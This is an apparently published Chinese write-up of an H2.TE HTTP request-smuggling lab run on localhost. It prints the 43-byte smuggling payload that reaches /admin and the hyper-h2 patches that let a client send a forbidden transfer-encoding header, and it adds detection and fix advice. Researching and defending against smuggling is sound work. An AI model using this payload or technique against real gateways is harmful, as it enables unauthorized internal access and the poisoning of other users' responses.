# H2.TE 降级走私：43 字节让后端多出一条 /admin 请求（附本地靶场）

> 状态：已发布（2026-12-15）。
> 靶场与可复跑脚本：<https://github.com/shichen521/http-smuggling-tecl-lab>（`node run-variants.mjs`，6 个变体 19 条断言全绿）。
> 边界：只复盘 127.0.0.1 上的网关模型，不指向任何具体产品/版本；真实网关需在授权环境逐版本验证。

## 结论先行

1. **H2.TE 的入口是“降级时没清干净的逐跳头”**：前端终止 HTTP/2，却把客户端带来的普通头 `transfer-encoding: chunked` 原样抄给 HTTP/1.1 后端；后端按 chunked 解析 DATA，遇到 `0\r\n\r\n` 就结束请求体，后面剩下的字节变成**同连接的下一条请求**。
2. **HTTP/2 本身没有 chunked 语义**：DATA 的结束由 `END_STREAM` 表示，`transfer-encoding` 是 RFC 9113 禁止的逐跳头。合规网关应当丢弃或拒绝；只有降级清理不干净的网关才会把它带给后端。
3. 本地模型里，43 字节的 H2 DATA 就够让后端多出一条带 `X-Internal: 1` 的 `GET /admin` 并拿到 flag；修复版删除逐跳头并按实际 DATA 长度重写 `content-length: 43` 后，走私消失。

## 报文与字节

### H2 侧（客户端发出）

```text
HEADERS
  :method           = POST
  :path             = /
  :scheme           = http
  :authority        = victim
  transfer-encoding = chunked

DATA (43 bytes)
  0\r\n\r\n
  GET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n
```

- `0\r\n\r\n` = 5 字节，chunked 终止块。
- `GET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n` = 38 字节。
- 没有 `content-length`。

### 漏洞网关发往后端（`H2TE_DUMP=1` 实测）

```text
POST / HTTP/1.1\r\n
Host: victim\r\n
transfer-encoding: chunked\r\n
\r\n
0\r\n\r\nGET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n
```

后端 TE 优先：读到 `0\r\n\r\n` 时请求体结束；缓冲区剩下的 38 字节被当成同连接的下一条请求，命中 `/admin` 和 `X-Internal: 1`，返回 flag。

### 修复版网关发往后端（实测）

```text
POST / HTTP/1.1\r\n
Host: victim\r\n
content-length: 43\r\n
\r\n
0\r\n\r\nGET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n
```

修复版删除全部逐跳头（含 `transfer-encoding`），按实际 DATA 长度重写 `content-length: 43`。后端把 43 字节整体当 POST / 的请求体，不再解析出第二条请求，响应不含 flag。

## 为什么合规的 hyper-h2 发不出，靶场怎么补

hyper-h2 是合规实现，在两道关卡拦住这个头：

1. **校验层** `validate_headers`：`_reject_connection_header` 看到 `transfer-encoding` 属于连接头集合，直接抛 `ProtocolError`；`_reject_te` 只管 `te` 头、只允许 `trailers`，本攻击用的普通头碰不到它。
2. **规范化层**（仅发送侧）`normalize_outbound_headers`：`_strip_connection_headers` 会把逐跳头静默删除。

只补第一道不够——客户端的 TE 头会在第二道被无声丢掉，网关根本收不到。靶场因此同时改两处，且只放行 `transfer-encoding: chunked` 一个口子：

```python
h2.utilities._reject_connection_header   # 只放行 transfer-encoding: chunked
h2.utilities._strip_connection_headers   # 除 transfer-encoding 外照删
```

这也说明：**真实攻击需要能发出违规头的客户端**（Burp、自定义 h2 栈或头值注入）；普通浏览器/合规库发不出来。

## 复现

```bash
git clone https://github.com/shichen521/http-smuggling-tecl-lab
cd http-smuggling-tecl-lab

# 六个变体、19 条断言（需 Node.js >= 18；V3–V6 需要 Python + hyper-h2）
node run-variants.mjs

# 单跑 H2.TE（3 条断言：control / exploit / fixed）
python h2te_lab.py

# 看网关真正发往后端的 H1.1 字节
H2TE_DUMP=1 python h2te_lab.py
```

参考环境：Python 3.14、hyper-h2 4.4.1。全部只监听 `127.0.0.1` 临时端口，不联网。

预期尾部：

```text
PASS v4-control: 直连后端 GET /admin 无内部头被拒 :: HTTP/1.1 404 Not Found
PASS v4-exploit: H2.TE 降级保留 TE 头走私命中 /admin :: status=200
PASS v4-fixed: 降级删除 TE 并按 DATA 重写 CL，不产生走私 :: status=200
WEB_TE_VARIANTS: PASS (19 断言，全绿)
```

## 模型假设与真实网关的差异

| 维度 | 本靶场 | 真实网关（Envoy/nginx/HAProxy/云 LB 等） |
|---|---|---|
| H2 头校验 | 用补丁放开 TE | 合规实现通常直接拒绝；攻击面在旧版本、自研或配置放宽 |
| 降级策略 | 照抄普通头 | 多数会重建头、删逐跳头、按 body 重算 CL |
| 上游连接 | 一条连接、同请求内流水线 | 连接池复用，走私可能命中下一个用户的请求（响应队列投毒） |
| 后端解析 | 故意做弱的 TE 优先解析器 | 各语言/框架对 TE、TE+CL、chunk 扩展处理不同，需实测 |
| 传输 | h2c 明文 | 多为 h2 over TLS/ALPN |
| 并发 | 单流 | 多流、HPACK 动态表、SETTINGS 都会影响时序 |

靶场证明的是**机制可复现**，不证明任何具体产品/版本存在漏洞。同一仓库的 `queue_poison.py` 已经把“连接复用导致响应投给下一个客户端”的模型单独做了一层：A 的走私响应被投给 B，A 的第二次请求又取走 B 的响应。

## 检测与修复

**边缘/网关侧（根治）**

1. HTTP/2 请求出现 `transfer-encoding`（以及 `connection`、`keep-alive`、`proxy-connection`、`upgrade`）→ 直接 400 或剥离；`te` 只允许 `trailers`。
2. 降级到 HTTP/1.1 时按“解析一次、规范化重写”处理：丢弃客户端框架头，用实际 body 长度生成 `content-length`，不要原样复制头块。
3. 后端拒绝 `transfer-encoding` 与 `content-length` 并存；对来自网关的请求只信网关重写后的框架头。

**检测/狩猎**

1. 差分：同一请求带/不带 `transfer-encoding: chunked` 各发一次，比较响应条数、状态码、响应体；带 TE 时若多出第二条响应或后端 400，说明两侧对框架理解不一致。
2. 在 h2 入口记录“h2 请求含逐跳头”事件并告警；正常客户端不应出现。
3. 上游 H1.1 访问日志里，同一连接短时间内出现 `POST /` + `GET /admin` 这类非预期流水线，可作为响应队列投毒的线索。
4. `curl --http2-prior-knowledge` 对 TE 头通常会剥离，不能单独作为验证工具；自写 h2 客户端最可控。

## 存疑点与边界

1. 没有打真实网关：结论只到“机制在本地模型里成立”。
2. 补丁改变了协议约束：hyper-h2 默认行为是 RFC 正确的；靶场为建模违规客户端才放开，真实攻击依赖的是能发出违规头的客户端。
3. 后端是玩具解析器：只测了 `0\r\n\r\n` 提前终止，chunk 扩展、多编码、TE 大小写混淆等变体尚未覆盖。
4. 未测 TLS/ALPN 与多流并发。
